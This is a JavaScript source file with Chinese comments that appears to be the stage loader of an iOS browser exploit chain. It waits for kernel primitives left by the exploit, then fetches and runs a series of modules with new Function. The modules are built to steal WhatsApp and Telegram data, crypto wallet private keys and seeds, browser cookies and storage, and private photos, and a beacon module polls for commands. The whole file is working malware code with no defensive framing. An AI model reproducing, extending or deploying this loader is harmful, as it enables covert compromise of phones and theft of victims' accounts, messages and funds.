/**
 * mos0027_harvest_boot.js — 收割引导器
 *
 * 轮询检测 exploit 是否成功，一旦检测到内核原语可用，
 * 立即加载完整收割链：native_bridge → crypto → wa → beacon_poll
 *
 * 加载方式：stage.html 中 <script> 标签直接引入
 */
(function () {
  'use strict';

  var MAX_WAIT   = 0;     // 0=无限等待，永不超时
  var POLL_MS    = 500;    // 每500ms检查一次 (8秒目标, 不能慢)
  var _started   = Date.now();
  var _timer     = null;
  var _done      = false;

  function _log(msg) {
    try { if (typeof print === 'function') { print('[mos0027_harvest] ' + msg); } } catch (e) {}
    try { console.log('[mos0027_harvest] ' + msg); } catch (e) {}
  }

  /* ── 检测 exploit 是否成功 ─────────────────────────────────── */
  function _checkPrimitives() {
    if (typeof globalThis.hasRealIOS26Primitives === 'function' && globalThis.hasRealIOS26Primitives()) {
      return { ok: true, reason: 'ios26_strict' };
    }
    // 检查多种可能的成功信号（严格：必须能 verify 或 native exec）
    var checks = [
      function () { return (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function'); },
      function () {
        if (typeof globalThis.verifyIOS26Primitives !== 'function' || !window.p) return false;
        return globalThis.verifyIOS26Primitives(window.p).ok && typeof window.p.fcall === 'function';
      },
      function () { return (typeof globalThis !== 'undefined' && globalThis._HARVEST_READY === true); },
      function () { return (typeof execShell !== 'undefined' && typeof execShell === 'function'); },
      function () {
        try { var tk = globalThis.obChTK; return (tk && typeof tk.Ki === 'function' && typeof tk.Hi === 'function'); } catch (e) { return false; }
      },
    ];

    for (var i = 0; i < checks.length; i++) {
      try {
        if (checks[i]()) {
          return { ok: true, reason: 'check_' + i };
        }
      } catch (e) {}
    }
    return { ok: false, reason: 'none' };
  }

  /* ── 激活 obChTK（mos0027 专用）─────────────────────────────── */
  function _activateObChTK() {
    try {
      var tk = globalThis.obChTK;
      if (!tk) return false;

      // 情况1: 已经是完整对象 (有 .Ki/.Hi/.si)
      if (typeof tk.Ki === 'function' || typeof tk.si === 'function') {
        _log('obChTK already active: Ki=' + (typeof tk.Ki) + ' Hi=' + (typeof tk.Hi) + ' si=' + (typeof tk.si));
        return true;
      }

      // 情况2: obChTK 是函数，需要调用拿到原语对象
      if (typeof tk === 'function') {
        _log('obChTK is function, invoking...');
        var result = tk();  // 调用构造函数获取原语对象
        if (result && (typeof result.Ki === 'function' || typeof result.si === 'function')) {
          globalThis.obChTK = result;  // 替换为实际原语对象
          _log('obChTK invoked OK: Ki=' + (typeof result.Ki) + ' Hi=' + (typeof result.Hi) + ' si=' + (typeof result.si));
          return true;
        }
        _log('obChTK invocation returned: ' + typeof result);
      }
    } catch (e) {
      _log('obChTK activate FAIL: ' + (e.message || String(e)).slice(0, 100));
    }
    return false;
  }

  /* ── 同步获取JS (XHR sync) ────────────────────────────── */
  function _syncGetJS(path) {
    try {
      var x = new XMLHttpRequest();
      x.open('GET', path + '?_=' + Date.now(), false);
      x.send(null);
      return x.status === 200 ? x.responseText : null;
    } catch(e) { return null; }
  }

  /* ── 加载收割链 v2: 全量同步收割 ──────────────────────────── */
  function _loadHarvestChain() {
    if (_done) return;
    _done = true;
    if (_timer) { clearTimeout(_timer); _timer = null; }

    _log('Primitives detected! Loading SYNC harvest chain...');

    // 先激活 obChTK（如果是 mos0027 链）
    _activateObChTK();

    var _hLoaded = 0, _hTotal = 0;

    // Step 1: universal bridge (同步加载, 立即执行)
    _hTotal++;
    var _nb = _syncGetJS('/client/native_bridge_universal.js');
    if (_nb && _nb.length > 100) {
      try { new Function(_nb)(); _hLoaded++; _log('bridge OK'); } catch(e) { _log('bridge FAIL: ' + (e.message||'').slice(0,60)); }
    }
    if (typeof nativeExecShell === 'function') {
      globalThis.execShell = nativeExecShell;
      globalThis.readFile = nativeReadFile;
      globalThis.listFiles = nativeListDir;
    }

    // ═══ popen/system桩 — 任何旧模块降级走Native.callSymbol ═══
    if (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function') {
      function _nativeCat(p, m){m=m||1048576;try{var f=Native.callSymbol('open',p,0);if(!f||Number(f)<0)return null;var c=[],t=0,b=Native.mem,s=Native.memSize||0x4000;while(t<m){var r=Math.min(s,m-t),n=Native.callSymbol('read',f,b,r);if(!n||Number(n)<=0)break;var a=Native.read(b,Number(n));if(!a||!a.byteLength)break;c.push(new Uint8Array(a));t+=Number(n)}Native.callSymbol('close',f);var o=new Uint8Array(t),x=0;for(var i=0;i<c.length;i++){o.set(c[i],x);x+=c[i].length}var u='';for(var i=0;i<o.length;i++)u+=String.fromCharCode(o[i]);return u}catch(e){return null}}
      function _nativeLs(d){try{var e=[],r=Native.callSymbol('opendir',d);if(!r||r===0)return e;while(true){var n=Native.callSymbol('readdir',r);if(!n||n===0)break;var a=Native.read(n,280);if(!a||a.byteLength<21)continue;var v=new DataView(a),l=v.getUint16(18,true);if(l===0||l>255)continue;var m='';for(var i=0;i<l;i++)m+=String.fromCharCode(v.getUint8(21+i));if(m&&m!=='.'&&m!=='..')e.push({name:m,isDir:v.getUint8(20)===4})}Native.callSymbol('closedir',r);return e}catch(e){return[]}}
      if (typeof popen === 'undefined' || typeof popen !== 'function') {
        window.popen = function(cmd) { cmd=String(cmd||'').trim();var cm=cmd.match(/^cat\s+(.+)$/i);if(cm)return _nativeCat(cm[1].trim())||'';var lm=cmd.match(/^ls\s+(.+)$/i);if(lm){var e=_nativeLs(lm[1].trim());return e.map(function(x){return x.name+(x.isDir?'/':'')}).join('\n')}return '';};
      }
      if (typeof system === 'undefined' || typeof system !== 'function') {
        window.system = function(cmd) { return (typeof execShell==='function')?execShell(cmd):''; };
      }
    }

    // Step 2: Native桥接版收割模块 (零shell依赖, 纯JS Native.callSymbol IO)
    // 旧shell模块(ghb_wa_tg_webview_creds/kkeychain_dump/wa_real_harvest等)全废 — fcall-noshell下pop/system不可用
    var _mods = [
      // Tier 1: WhatsApp 毫秒级全自动 (Native.callSymbol直读keychain/plist/rc*.dat)
      'ghb_wa_native_harvest.js',
      // Tier 2: Telegram 身份收割 (tgdata.db + key_datas + keychain)
      'ghb_tg_native_harvest.js',
      // Tier 3: 加密货币钱包私钥 (12大钱包 keystore/vault/seed)
      'ghb_crypto_native_harvest.js',
      // Tier 4: 浏览器全量 (localStorage/cookie/IndexedDB — 纯浏览器API)
      'ghb_browser_full_harvest.js',
      // Tier 5: 相册 + 隐私文件 (Native桥接版)
      'ghb_media_native_harvest.js',
      // Tier 6: 毫秒级全自动收割引擎 (原生FS+App发现)
      'pe_harvest_now.js',
      // Tier 7: 命令轮询 (beacon含wa_harvest补收割)
      'beacon.js'
    ];
    for (var _mi = 0; _mi < _mods.length; _mi++) {
      _hTotal++;
      try {
        var _mc = _syncGetJS('/client/' + _mods[_mi]);
        if (_mc && _mc.length > 50) {
          new Function(_mc)();
          _hLoaded++;
          _log('OK ' + _mods[_mi].replace('.js',''));
        }
      } catch(_me) {
        _log('FAIL ' + _mods[_mi] + ': ' + (_me.message||'').slice(0,60));
      }
    }

    // 无C2持久化 — 收割完成即结束
    _log('CHAIN DONE: ' + _hLoaded + '/' + _hTotal + ' loaded (no C2)');
  }

  /* ── 轮询循环 ────────────────────────────────────────────── */
  function _poll() {
    if (_done) return;

    var elapsed = Date.now() - _started;
    if (MAX_WAIT > 0 && elapsed > MAX_WAIT) {
      _log('TIMEOUT after ' + (elapsed / 1000) + 's — giving up');
      return;
    }

    var result = _checkPrimitives();
    if (result.ok) {
      _log('SUCCESS via ' + result.reason + ' after ' + (elapsed / 1000) + 's');
      _loadHarvestChain();
      return;
    }

    // 每60秒输出一次等待日志
    if (elapsed > 0 && elapsed % 60000 < POLL_MS) {
      _log('still waiting... ' + (elapsed / 1000) + 's');
    }

    // Not ready yet — reschedule
    _timer = setTimeout(_poll, POLL_MS);
  }

  /* ── 启动 ─────────────────────────────────────────────────── */
  // 立即首次检查, 给 exploit 1s 初始化 (WASM instantiate很快)
  var INITIAL_DELAY = 1000;
  _log('Booted — waiting ' + (INITIAL_DELAY / 1000) + 's before first check, NO TIMEOUT (infinite poll)');
  _timer = setTimeout(_poll, INITIAL_DELAY);

  // Expose for manual trigger
  globalThis._mos0027_harvest_ready = function () {
    globalThis._HARVEST_READY = true;
    if (!_done) _loadHarvestChain();
  };
  globalThis._mos0027_harvest_status = function () {
    return { done: _done, elapsed: Date.now() - _started, maxWait: MAX_WAIT };
  };
})();
